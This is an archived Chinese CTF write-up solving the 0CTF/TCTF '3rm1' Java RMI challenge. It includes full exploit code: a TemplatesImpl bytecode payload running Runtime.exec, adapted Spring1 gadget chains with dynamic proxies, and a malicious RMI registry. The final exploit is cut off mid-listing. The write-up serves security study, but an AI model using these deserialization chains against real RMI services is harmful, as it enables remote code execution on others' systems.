---
title: 3rm1 tctf/0ctf wp – View of Thai
author: viewofthai
blog_name: View of Thai – ththaiai的小站
blog_url: https://www.viewofthai.link/
source_url: https://www.viewofthai.link/2024/03/08/3rm1-tctf-0ctf-wp
published_at: '2024-03-08'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 3rm1 tctf/0ctf wp 代码审计 有客户端（flag）和服务端 jdk8u201 (！=jdk8u…
license: 版权归原作者所有
content_hash: sha256:cd2ac76b6f8d3c3f21788f4292e97860e23b9868f5b4c7f737dc81d734bf0e2b
---

> **原文标题**：3rm1 tctf/0ctf wp – View of Thai
> **作者 / 博客**：viewofthai（[View of Thai – ththaiai的小站](https://www.viewofthai.link/)）
> **原文链接**：<https://www.viewofthai.link/2024/03/08/3rm1-tctf-0ctf-wp>
> **发布日期**：2024-03-08 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 3rm1 tctf/0ctf wp

## 代码审计

有客户端（flag）和服务端

jdk8u201 (！=jdk8u121，无JEP290限制；jdk>191, 若jndi注入需要考虑高版本)

客户端

非spring

javawebmvc，核心代码

```
            try {
                LocateRegistry.getRegistry("rmiserver", 1099).lookup(t.getRequestURI().getQuery()).sayHello("yxxx");
            } catch (Exception e) {
                response = "0ops, something wrong!";
            }
```

存在lookup方法且可控

值得注意的是前面已经`getRegistry("rmiserver", 1099)`了，也就是服务ip和port看似不可控（指向了题目服务端）

其他类：（一看就是用来绕rmi高版本的）

```
MyInvocationHandler（起到InvocationHandler的作用）
Gadget （提供了readObject和一些反射修改方法）
ClientUserImpl（实现了UserInter，是个demo类）
其余类不是很重要
```

服务端

绑定到UserImpl上，是个demo

## 思路

审计得到2点

1.lookup可控但getRegistry("rmiserver", 1099)，限制了ip:port

2.假如第1点可以绕过，那么需要考虑高版本jndi的情形，使用题目给的demo构造反序列化

由于题目给了很多demo类，所以认为第1点大概率是可以绕的，并且有jndi互相攻击的前科

## 背景

jndi互相攻击：[【技术干货】RMI-攻击方式总结 - 知乎 (zhihu.com)](https://zhuanlan.zhihu.com/p/426402537)

提到过Register攻击Server&Client（JRMP 服务端攻击 JRMP 客户端）

学了一下https://i.blackhat.com/eu-19/Wednesday/eu-19-An-Far-Sides-Of-Java-Remote-Protocols.pdf

知道了绕过高版本jdk限制除本地服务外的其它连接来注册对象（CVE-2019-2684），

打算工具一把梭https://github.com/qtc-de/remote-method-guesser

验证了一下urldns可以打通，说明存在反序列化，找可以rce的链子

之前学cc1的时候，得知jdk8u65之后删除了AnnotationInvocationHandler.readObject方法

题目有MyInvocationHandler方法

## 分析

### 类的特点

Gadget有readObject->一眼入口

```
    private void readObject(ObjectInputStream inputStream) throws IOException, ClassNotFoundException {
        inputStream.defaultReadObject();
        // 这个看不懂，大概不是正常的readObject
        try {
            findMethod(this.user.getGirlFriend().getClass(), this.mName).invoke(this.user.getGirlFriend(), new Object[0]);
            //调用这个method
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    // 反射获取methodName的方法
    private Method findMethod(Class clazz, String methodName) throws NoSuchMethodException {
        Method method = clazz.getDeclaredMethod(methodName, new Class[0]);
        method.setAccessible(true);
        return method;
    }
```

readObject功能：调用this.user.getGirlFriend().getClass()的一个方法

this.user.getGirlFriend().getClass()是demo类ClientUserImpl，我们可以new完后反射修改里面的属性和方法

看到Friend getGirlFriend() throws RemoteException;

得知getGirlFriend一定是返回一个Friend类，

看到public interface Friend extends Remote

得知getGirlFriend一定是返回一个Remote类（接口）

调用继承remote的类的任意方法-》rce

卡了

后面给了hint(ysoserial’s spring1) ,

学一下

猜对了，用的getTemplateImpl（因为jdk自带）

```
package org.apache.commons.collections;

import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class ccone {
    public static void setValue(String name, Object target, Object value) {
        try {
            Field field = target.getClass().getDeclaredField(name);
            field.setAccessible(true);
            field.set(target, value);
        } catch (Exception ignore) {
        }
    }

    public static void setValue(Object target, String name, Object value) throws Exception {
        Class c = target.getClass();
        Field field = c.getDeclaredField(name);
        field.setAccessible(true);
        field.set(target,value);
    }

    public static byte[] getTemplatesImpl(String cmd) {
        try {
            ClassPool pool = ClassPool.getDefault();
            CtClass ctClass = pool.makeClass("Evil");
            CtClass superClass = pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet");
            ctClass.setSuperclass(superClass);
            CtConstructor constructor = ctClass.makeClassInitializer();
            constructor.setBody(" try {\n" +
                    " Runtime.getRuntime().exec(\"" + cmd +
                    "\");\n" +
                    " } catch (Exception ignored) {\n" +
                    " }");
            byte[] bytes = ctClass.toBytecode();
            ctClass.defrost();
            return bytes;
        } catch (Exception e) {
            e.printStackTrace();
            return new byte[]{};
        }
    }

    public static void main(String[] args) throws Exception {

        TemplatesImpl templates = new TemplatesImpl();
        setValue(templates,"_name", "aaa");

        byte[] code = getTemplatesImpl("calc");
        byte[][] bytecodes = {code};
        setValue(templates, "_bytecodes", bytecodes);
        setValue(templates,"_tfactory", new TransformerFactoryImpl());

        templates.newTransformer();

    }
}
```

弹计算器了

因为题目这个是调方法

![image-20240305164740214](./images/01.webp)

尝试action.invoke一下也成了

```
    public static void main(String[] args) throws Exception {

        TemplatesImpl templates = new TemplatesImpl();
        setValue(templates,"_name", "aaa");

        byte[] code = getTemplatesImpl("calc");
        byte[][] bytecodes = {code};
        setValue(templates, "_bytecodes", bytecodes);
        setValue(templates,"_tfactory", new TransformerFactoryImpl());

        //templates.newTransformer();

        Class persons = Class.forName("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl");
        Method action = persons.getMethod("newTransformer");
        action.invoke(templates);

    }
```

谈计算器(相当于测了一下反射)

### spring1

![image-20240306131952914](./images/02.webp)

对应一下前面类的特点，替换掉原来的链

```
//org.springframework.core.SerializableTypeWrapper.MethodInvokeTypeProvider
com.ctf.threermi.Gadget
//org.springframework.beans.factory.support.AutowireUtils.ObjectFactoryDelegatingInvocationHandler
com.ctf.threermi.MyInvocationHandler
//sun.reflect.annotation.AnnotationInvocationHandler 这个自带，不用改
sun.reflect.annotation.AnnotationInvocationHandler
```

贴个调好的spring1exp

```
package exp;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import org.springframework.beans.factory.ObjectFactory;

import javax.rmi.CORBA.Util;
import javax.xml.transform.Templates;
import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.*;
import java.util.HashMap;

public class SpringExp {
    public static byte[] getTemplatesImpl(String cmd) {
        try {
            ClassPool pool = ClassPool.getDefault();
            CtClass ctClass = pool.makeClass("Evil");
            CtClass superClass = pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet");
            ctClass.setSuperclass(superClass);
            CtConstructor constructor = ctClass.makeClassInitializer();
            constructor.setBody(" try {\n" +
                    " Runtime.getRuntime().exec(\"" + cmd +
                    "\");\n" +
                    " } catch (Exception ignored) {\n" +
                    " }");
            byte[] bytes = ctClass.toBytecode();
            ctClass.defrost();
            return bytes;
        } catch (Exception e) {
            e.printStackTrace();
            return new byte[]{};
        }
    }
    public static void setValue(Object target, String name, Object value) throws Exception {
        Class c = target.getClass();
        Field field = c.getDeclaredField(name);
        field.setAccessible(true);
        field.set(target,value);
    }

    public  static  void  serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public  static  Object  unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    public static void main(String[] args) throws Exception {
        // templateImpl
        TemplatesImpl tmpl = new TemplatesImpl();
        setValue(tmpl,"_name", "aaa");

        byte[] code = getTemplatesImpl("calc");
        byte[][] bytecodes = {code};
        setValue(tmpl, "_bytecodes", bytecodes);
        setValue(tmpl,"_tfactory", new TransformerFactoryImpl());

        // 使用 AnnotationInvocationHandler 动态代理
        Class<?>  c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> constructor = c.getDeclaredConstructors()[0];
        constructor.setAccessible(true);

        HashMap<String, Object> map = new HashMap<>();
        map.put("getObject", tmpl);

        // 使用动态代理初始化 AnnotationInvocationHandler
        InvocationHandler invocationHandler = (InvocationHandler) constructor.newInstance(Target.class, map);

        // 使用 AnnotationInvocationHandler 动态代理 ObjectFactory 的 getObject 方法，使其返回 TemplatesImpl
        ObjectFactory<?> factory = (ObjectFactory<?>) Proxy.newProxyInstance(
                ClassLoader.getSystemClassLoader(), new Class[]{ObjectFactory.class}, invocationHandler);
        // 当触发factory.getObject()方法时，返回值就被修改为tmpl

        // test :  factory.toString();

        //ObjectFactoryDelegatingInvocationHandler 的 invoke 方法触发 ObjectFactory 的 getObject
        //并且会调用 method.invoke(返回值,args)
        //此时返回值被我们使用动态代理改为了 TemplatesImpl
        //接下来需要 method 是 newTransformer()，就可以触发调用链了
        Class<?>       clazz          = Class.forName("org.springframework.beans.factory.support.AutowireUtils$ObjectFactoryDelegatingInvocationHandler");
        Constructor<?> ofdConstructor = clazz.getDeclaredConstructors()[0];
        ofdConstructor.setAccessible(true);
        // 使用动态代理出的 ObjectFactory 类实例化 ObjectFactoryDelegatingInvocationHandler
        InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance(factory);

        //HashMap hashMap = (HashMap) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),HashMap.class.getInterfaces(),ofdHandler);
        //hashMap.get(1);
        // ObjectFactoryDelegatingInvocationHandler 本身就是个 InvocationHandler
        // 使用它来代理一个类，这样在这个类调用时将会触发 ObjectFactoryDelegatingInvocationHandler 的 invoke 方法
        // 我们用它代理一个既是 Type 类型又是 Templates(TemplatesImpl 父类) 类型的类
        // 这样这个代理类同时拥有两个类的方法，既能被强转为 TypeProvider.getType() 的返回值，又可以在其中找到 newTransformer 方法
        Type typeTemplateProxy = (Type) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
                new Class[]{Type.class, Templates.class}, ofdHandler);

        // typeTemplateProxy.hashCode();

        // 接下来代理  TypeProvider 的 getType() 方法，使其返回我们创建的 typeTemplateProxy 代理类
        HashMap<String, Object> map2 = new HashMap<>();
        map2.put("getType", typeTemplateProxy);

        InvocationHandler newInvocationHandler = (InvocationHandler) constructor.newInstance(Target.class, map2);

        Class<?> typeProviderClass = Class.forName("org.springframework.core.SerializableTypeWrapper$TypeProvider");
        // 使用 AnnotationInvocationHandler 动态代理 TypeProvider 的 getType 方法，使其返回 typeTemplateProxy
        Object typeProviderProxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
                new Class[]{typeProviderClass}, newInvocationHandler);

        // 初始化 MethodInvokeTypeProvider
        Class<?>       clazz2 = Class.forName("org.springframework.core.SerializableTypeWrapper$MethodInvokeTypeProvider");
        Constructor<?> cons   = clazz2.getDeclaredConstructors()[0];
        cons.setAccessible(true);
        // 由于 MethodInvokeTypeProvider 初始化时会立即调用  ReflectionUtils.invokeMethod(method, provider.getType())
        // 所以初始化时我们随便给个 Method，methodName 我们使用反射写进去
        Object objects = cons.newInstance(typeProviderProxy, Object.class.getMethod("toString"), 0);
        Field field   = clazz2.getDeclaredField("methodName");
        field.setAccessible(true);
        field.set(objects, "newTransformer");

        //serialize(objects);
        unserialize("ser.bin");

    }
}
```

### AnnotationInvocationHandler

![image-20240306133938614](./images/03.webp)

看到选中部分的数据类型和getObject方法

修改一下

```
        // 使用 AnnotationInvocationHandler 动态代理
        Class<?>  c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> constructor = c.getDeclaredConstructors()[0];
        constructor.setAccessible(true);

        HashMap<String, Object> map = new HashMap<>();
        //map.put("getObject", templates);
        map.put("getObject", templates);
        // 使用动态代理初始化 AnnotationInvocationHandler
        InvocationHandler invocationHandler = (InvocationHandler) constructor.newInstance(Target.class, map);

        // 使用 AnnotationInvocationHandler 动态代理 FactoryInter 的 getObject 方法，使其返回 TemplatesImpl
        FactoryInter factory = (FactoryInter) Proxy.newProxyInstance(
                ClassLoader.getSystemClassLoader(), new Class[]{FactoryInter.class}, invocationHandler);
```

![image-20240306134205426](./images/04.webp)

### MyInvocationHandler

替换原本的ObjectFactoryDelegatingInvocationHandler

![image-20240306135104556](./images/05.webp)

UserInter是因为

![image-20240306134823798](./images/06.webp)

代码修改如下

```
        //MyInvocationHandler 的 invoke 方法触发 FactoryInter 的 getObject
        //并且会调用 method.invoke(返回值,args)
        //此时返回值被我们使用动态代理改为了 TemplatesImpl
        //接下来需要 method 是 newTransformer()，就可以触发调用链了
        Class<?>       clazz          = Class.forName("com.ctf.threermi.MyInvocationHandler");
        Constructor<?> ofdConstructor = clazz.getDeclaredConstructors()[0];
        ofdConstructor.setAccessible(true);
        // 使用动态代理出的 ObjectFactory 类实例化 ObjectFactoryDelegatingInvocationHandler
        InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance(factory);

        //HashMap hashMap = (HashMap) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),HashMap.class.getInterfaces(),ofdHandler);
        //hashMap.get(1);
        // MyInvocationHandler 本身就是个 InvocationHandler
        // 使用它来代理一个类，这样在这个类调用时将会触发 MyInvocationHandler 的 invoke 方法
        // 我们用它代理一个既是 Type 类型又是 Templates(TemplatesImpl 父类) 类型的类
        // 这样这个代理类同时拥有两个类的方法，既能被强转为 TypeProvider.getType() 的返回值，又可以在其中找到 newTransformer 方法
        Friend typeTemplateProxy = (Friend) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
                new Class[]{Friend.class, Templates.class}, ofdHandler);

        // 接下来代理  UserInter 的 getGirlFriend() 方法，使其返回我们创建的 (UserInter)typeTemplateProxy 代理类
        HashMap<String, Object> map2 = new HashMap<>();
        map2.put("getGirlFriend", typeTemplateProxy);

        InvocationHandler newInvocationHandler = (InvocationHandler) constructor.newInstance(Target.class, map2);

        Class<?> typeProviderClass = Class.forName("com.ctf.threermi.UserInter");
        // 使用 AnnotationInvocationHandler 动态代理 TypeProvider 的 getType 方法，使其返回 typeTemplateProxy
        Object typeProviderProxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
                new Class[]{typeProviderClass}, newInvocationHandler);
```

### Gadget

因为

![image-20240306135718410](./images/07.webp)

所以

![image-20240306135818786](./images/08.webp)

```
        // 初始化 Gadget
        Class<?>       clazz2 = Class.forName("com.ctf.threermi.Gadget");
        Constructor<?> cons   = clazz2.getDeclaredConstructors()[0];
        cons.setAccessible(true);
        // 由于 MethodInvokeTypeProvider 初始化时会立即调用  ReflectionUtils.invokeMethod(method, provider.getType())
        // 所以初始化时我们随便给个 Method，methodName 我们使用反射写进去
        Object objects = cons.newInstance(typeProviderProxy, Object.class.getMethod("toString"), 0);
```

xs，跑完后报错，发现构造函数没改

![image-20240306140038790](./images/09.webp)

一看MyInvocationHandler没有构造函数

![image-20240306170606280](./images/10.webp)

所以FactotyInter要自己改

```
        // 使用动态代理出的 ObjectFactory 类实例化 ObjectFactoryDelegatingInvocationHandler
        //InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance(factory);
        InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance();
        setValue(ofdHandler,"object",factory);
```

Gadget也没有构造函数，需要自己setValue

![image-20240306171454148](./images/11.webp)

```
        //Object objects = cons.newInstance(typeProviderProxy, Object.class.getMethod("toString"), 0);
        Object objects = cons.newInstance();

        setValue(objects,"mName","newTransformer");
        setValue(objects,"user",typeProviderProxy);
```

### 最终exp-jdk8u65

```
package exp;

import com.ctf.threermi.FactoryInter;
import com.ctf.threermi.Friend;
import com.ctf.threermi.UserInter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import org.springframework.beans.factory.ObjectFactory;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.*;
import java.util.HashMap;

public class Demo {

    public  static  void  serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser1.bin"));
        oos.writeObject(obj);
    }

    public  static  Object  unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    public static void setValue(Object target, String name, Object value) throws Exception {
        Class c = target.getClass();
        Field field = c.getDeclaredField(name);
        field.setAccessible(true);
        field.set(target,value);
    }

    public static byte[] getTemplatesImpl(String cmd) {
        try {
            ClassPool pool = ClassPool.getDefault();
            CtClass ctClass = pool.makeClass("Evil");
            CtClass superClass = pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet");
            ctClass.setSuperclass(superClass);
            CtConstructor constructor = ctClass.makeClassInitializer();
            constructor.setBody(" try {\n" +
                    " Runtime.getRuntime().exec(\"" + cmd +
                    "\");\n" +
                    " } catch (Exception ignored) {\n" +
                    " }");
            byte[] bytes = ctClass.toBytecode();
            ctClass.defrost();
            return bytes;
        } catch (Exception e) {
            e.printStackTrace();
            return new byte[]{};
        }
    }

    public static void main(String[] args) throws Exception {

        TemplatesImpl templates = new TemplatesImpl();
        setValue(templates, "_name", "aaa");

        byte[] code = getTemplatesImpl("calc");
        byte[][] bytecodes = {code};
        setValue(templates, "_bytecodes", bytecodes);
        setValue(templates, "_tfactory", new TransformerFactoryImpl());

        // 使用 AnnotationInvocationHandler 动态代理
        Class<?>  c = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> constructor = c.getDeclaredConstructors()[0];
        constructor.setAccessible(true);

        HashMap<String, Object> map = new HashMap<>();
        //map.put("getObject", templates);
        map.put("getObject", templates);
        // 使用动态代理初始化 AnnotationInvocationHandler
        InvocationHandler invocationHandler = (InvocationHandler) constructor.newInstance(Target.class, map);

        // 使用 AnnotationInvocationHandler 动态代理 FactoryInter 的 getObject 方法，使其返回 TemplatesImpl
        FactoryInter factory = (FactoryInter) Proxy.newProxyInstance(
                ClassLoader.getSystemClassLoader(), new Class[]{FactoryInter.class}, invocationHandler);

        // 当触发FactoryInter.getObject()方法时，返回值就被修改为tmpl

        // test :  factory.toString();

        //MyInvocationHandler 的 invoke 方法触发 FactoryInter 的 getObject
        //并且会调用 method.invoke(返回值,args)
        //此时返回值被我们使用动态代理改为了 TemplatesImpl
        //接下来需要 method 是 newTransformer()，就可以触发调用链了
        Class<?>       clazz          = Class.forName("com.ctf.threermi.MyInvocationHandler");
        Constructor<?> ofdConstructor = clazz.getDeclaredConstructors()[0];
        ofdConstructor.setAccessible(true);
        // 使用动态代理出的 ObjectFactory 类实例化 ObjectFactoryDelegatingInvocationHandler
        //InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance(factory);
        InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance();
        setValue(ofdHandler,"object",factory);

        //HashMap hashMap = (HashMap) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),HashMap.class.getInterfaces(),ofdHandler);
        //hashMap.get(1);
        // MyInvocationHandler 本身就是个 InvocationHandler
        // 使用它来代理一个类，这样在这个类调用时将会触发 MyInvocationHandler 的 invoke 方法
        // 我们用它代理一个既是 Type 类型又是 Templates(TemplatesImpl 父类) 类型的类
        // 这样这个代理类同时拥有两个类的方法，既能被强转为 TypeProvider.getType() 的返回值，又可以在其中找到 newTransformer 方法
        Friend typeTemplateProxy = (Friend) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
                new Class[]{Friend.class, Templates.class}, ofdHandler);

        // 接下来代理  UserInter 的 getGirlFriend() 方法，使其返回我们创建的 (UserInter)typeTemplateProxy 代理类
        HashMap<String, Object> map2 = new HashMap<>();
        map2.put("getGirlFriend", typeTemplateProxy);

        InvocationHandler newInvocationHandler = (InvocationHandler) constructor.newInstance(Target.class, map2);

        Class<?> typeProviderClass = Class.forName("com.ctf.threermi.UserInter");
        // 使用 AnnotationInvocationHandler 动态代理 TypeProvider 的 getType 方法，使其返回 typeTemplateProxy
        Object typeProviderProxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
                new Class[]{typeProviderClass}, newInvocationHandler);

        // 初始化 Gadget
        Class<?>       clazz2 = Class.forName("com.ctf.threermi.Gadget");
        Constructor<?> cons   = clazz2.getDeclaredConstructors()[0];
        cons.setAccessible(true);
        // 由于 MethodInvokeTypeProvider 初始化时会立即调用  ReflectionUtils.invokeMethod(method, provider.getType())
        // 所以初始化时我们随便给个 Method，methodName 我们使用反射写进去
        //Object objects = cons.newInstance(typeProviderProxy, Object.class.getMethod("toString"), 0);
        Object objects = cons.newInstance();

        setValue(objects,"mName","newTransformer");
        setValue(objects,"user",typeProviderProxy);

//        serialize(objects);
        unserialize("ser1.bin");

    }

}
```

![image-20240306174020165](./images/12.webp)

### RemoteObjectInvocationHandler

对照wp发现不一样，原来是高版本AnnotationInvocationHandler已经被移除了，我们需要重新找到一个类似于AnnotationInvocationHandler的代理类

![image-20240307202505587](./images/13.webp)

用codeql找一下这个特征

```
import java

from Class c
where c.getASupertype().hasName("InvocationHandler")
    and
    c.getASupertype*() instanceof TypeSerializable
select c
```

结果找到RemoteObjectInvocationHandler

它的invoke

```
public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
    ......
    return invokeRemoteMethod(proxy, method, args);
}
private Object invokeRemoteMethod(Object proxy, Method method, Object[] args) throws Exception {
    ......
        if (!(proxy instanceof Remote)) {
            throw new IllegalArgumentException("proxy not Remote instance");
        }
        return ref.invoke((Remote) proxy, method, args, getMethodHash(method));
    ......
}
```

和annotionInvocationHandler在有些类似，但是感觉和ObjectFactoryDelegatingInvocationHandler更像一些，我们先用反射造一下

![image-20240307210311995](./images/14.webp)

看到构造方法

![image-20240307202606727](./images/15.webp)

ref 是一个远程引用（高版本的reference工厂类），里面保存着服务端的对象信息。就像我们调用 Registry 的 bind 方法时，绑定的也是远程引用。

意思是说，我们另外开启一个服务端，让客户端从我们的服务端调用我们自定义的远程方法 getObject 和 getGirlFriend

构造出 RemoteObjectInvocationHandler 中的 ref 参数研究了好久，

> 这里还是无法控制返回对象所以还是不能直接替换AnnotationInvocationHandler这个类，但是又有另外一个攻击思路了。
>
> - 首先我们自己实现两个接口然后绑定到注册中心，这样ref中保存的就是我们的自己实现接口后的类。
> - 然后利用RemoteObjectInvocationHandler来代理UserInter接口让题目客户端反序列化时调用的方法是我们自己实现的方法，这样我们在自己实现的类里就能控制返回对象了。
>
> 例如这样，只需要让题目客户端调用到我们自己实现的类即能控制返回对象。
>
> ![image-20240307212914979](./images/16.webp)

由于没法直接换，所以MyInvocationHandler这里所需要的FactoryInter就要自己造，我写了个FactoryImpl 实现了 FactoryInter 接口

![image-20240307214758183](./images/17.webp)

```
package exp;

import com.ctf.threermi.FactoryInter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;

import static exp.Demo.setValue;

// FactoryImpl
public class FactoryImpl implements FactoryInter {
    @Override
    public Object getObject() throws Exception {
        TemplatesImpl templates = new TemplatesImpl();
        setValue(templates, "_name", "aaa");

        byte[] code = Demo.getTemplatesImpl("calc");
        byte[][] bytecodes = {code};
        setValue(templates, "_bytecodes", bytecodes);
        setValue(templates, "_tfactory", new TransformerFactoryImpl());
        return templates;
    }
}
```

然后我们需要起一个服务端，就模仿我们之前rmiServer的代码

![image-20240307215227611](./images/18.webp)

炮制一下

![image-20240307221209912](./images/19.webp)

```
public class RmiServerThai {
    public static void main(String[] args) throws RemoteException, AlreadyBoundException, InterruptedException {
        Registry registry = LocateRegistry.createRegistry(7777);
        FactoryImpl factoryImpl = new FactoryImpl();
        registry.bind("factoryImpl", factoryImpl);
        while (true){

            System.out.println("start evil server");
            sleep(1000);
        }

    }
}
```

TestTemplateImpl验证一下

```
public class TestTemplateImpl {
        public static void main(String[] args) throws Throwable {
            FactoryInter factoryInterlook = (FactoryInter) Naming.lookup("rmi://127.0.0.1:7777/factoryImpl");
            TemplatesImpl templates = (TemplatesImpl) factoryInterlook.getObject();
            templates.newTransformer();  // 测试远程类是否是有效的

        }
}
```

报错不能反序列化

![image-20240307221711832](./images/20.webp)

```
//        registry.bind("factoryImpl", factoryImpl);
        registry.bind("factoryImpl", UnicastRemoteObject.exportObject(factoryImpl, 7777));
```

改一下这里，因为绑定对象必须要是一个ref

![image-20240307221820808](./images/21.webp)

### UserImpl

实现 UserImpl#getGirlFriend 返回 friendTemplatesProxy

```
package exp;

import com.ctf.threermi.FactoryInter;
import com.ctf.threermi.Friend;
import com.ctf.threermi.MyInvocationHandler;
import com.ctf.threermi.UserInter;

import javax.xml.transform.Templates;
import java.lang.reflect.Proxy;
import java.rmi.Naming;
import java.rmi.RemoteException;

import static exp.Demo.setValue;

public class userImpl implements UserInter {
    @Override
    public String sayHello(String str) throws RemoteException {
        return null;
    }

    @Override
    public Friend getGirlFriend() throws Exception {
        FactoryInter factoryInterlook = (FactoryInter) Naming.lookup("rmi://127.0.0.1:7777/factoryImpl");
        MyInvocationHandler myInvocationHandler = new MyInvocationHandler();
        setValue(myInvocationHandler, "object", factoryInterlook);
        Friend friendTemplatesProxy = (Friend) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(), new Class[]{Templates.class, Friend.class}, myInvocationHandler);
        return friendTemplatesProxy;
    }
}
```

gadget#getObject

```
    public static Object getObject(String command) throws Throwable {
        UserInter userInter = (UserInter) Naming.lookup("rmi://127.0.0.1:7777/userImpl");
        Gadget gadget = new Gadget();
        setValue(gadget,"mName","newTransformer");
        setValue(gadget,"user",userInter);
        return gadget;
    }
```

注册中心攻击客户端，反序列化这个 Gadget

### 最终exp

```
package exp;

import com.ctf.threermi.FactoryInter;
import com.ctf.threermi.Friend;
import com.ctf.threermi.UserInter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import sun.rmi.server.UnicastRef;
import sun.rmi.transport.LiveRef;
import sun.rmi.transport.tcp.TCPEndpoint;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.rmi.Remote;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;
import java.rmi.server.RemoteObjectInvocationHandler;
import java.rmi.server.UnicastRemoteObject;
import java.util.HashMap;

import static sun.reflect.misc.FieldUtil.getField;

public class RealDemo {
    public  static  void  serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser1.bin"));
        oos.writeObject(obj);
    }

    public  static  Object  unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    public static void setValue(Object target, String name, Object value) throws Exception {
        Class c = target.getClass();
        Field field = c.getDeclaredField(name);
        field.setAccessible(true);
        field.set(target,value);
    }

    public static byte[] getTemplatesImpl(String cmd) {
        try {
            ClassPool pool = ClassPool.getDefault();
            CtClass ctClass = pool.makeClass("Evil");
            CtClass superClass = pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet");
            ctClass.setSuperclass(superClass);
            CtConstructor constructor = ctClass.makeClassInitializer();
            constructor.setBody(" try {\n" +
                    " Runtime.getRuntime().exec(\"" + cmd +
                    "\");\n" +
                    " } catch (Exception ignored) {\n" +
                    " }");
            byte[] bytes = ctClass.toBytecode();
            ctClass.defrost();
            return bytes;
        } catch (Exception e) {
            e.printStackTrace();
            return new byte[]{};
        }
    }

    public static Object getFieldValue(final Object obj, final String fieldName) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        return field.get(obj);
    }

    public static void main(String[] args) throws Exception {

        //RmiServer的代码
        Registry registry = LocateRegistry.createRegistry(7777);
        FactoryImpl factoryImpl = new FactoryImpl();
        // bind可以绑多个
        registry.bind("factoryImpl", UnicastRemoteObject.exportObject(factoryImpl, 7777));

        userImpl user = new userImpl();
        registry.bind("UserImpl", UnicastRemoteObject.exportObject(user, 7777));

        //制造ref
        //        ((UnicastRef) ((RemoteObjectInvocationHandler) ref).ref).getLiveRef().getEndpoint().getClass()
        InvocationHandler ref = Proxy.getInvocationHandler(registry.lookup("UserImpl"));
        Field field =  ref.getClass().getSuperclass().getDeclaredField("ref");
        field.setAccessible(true);
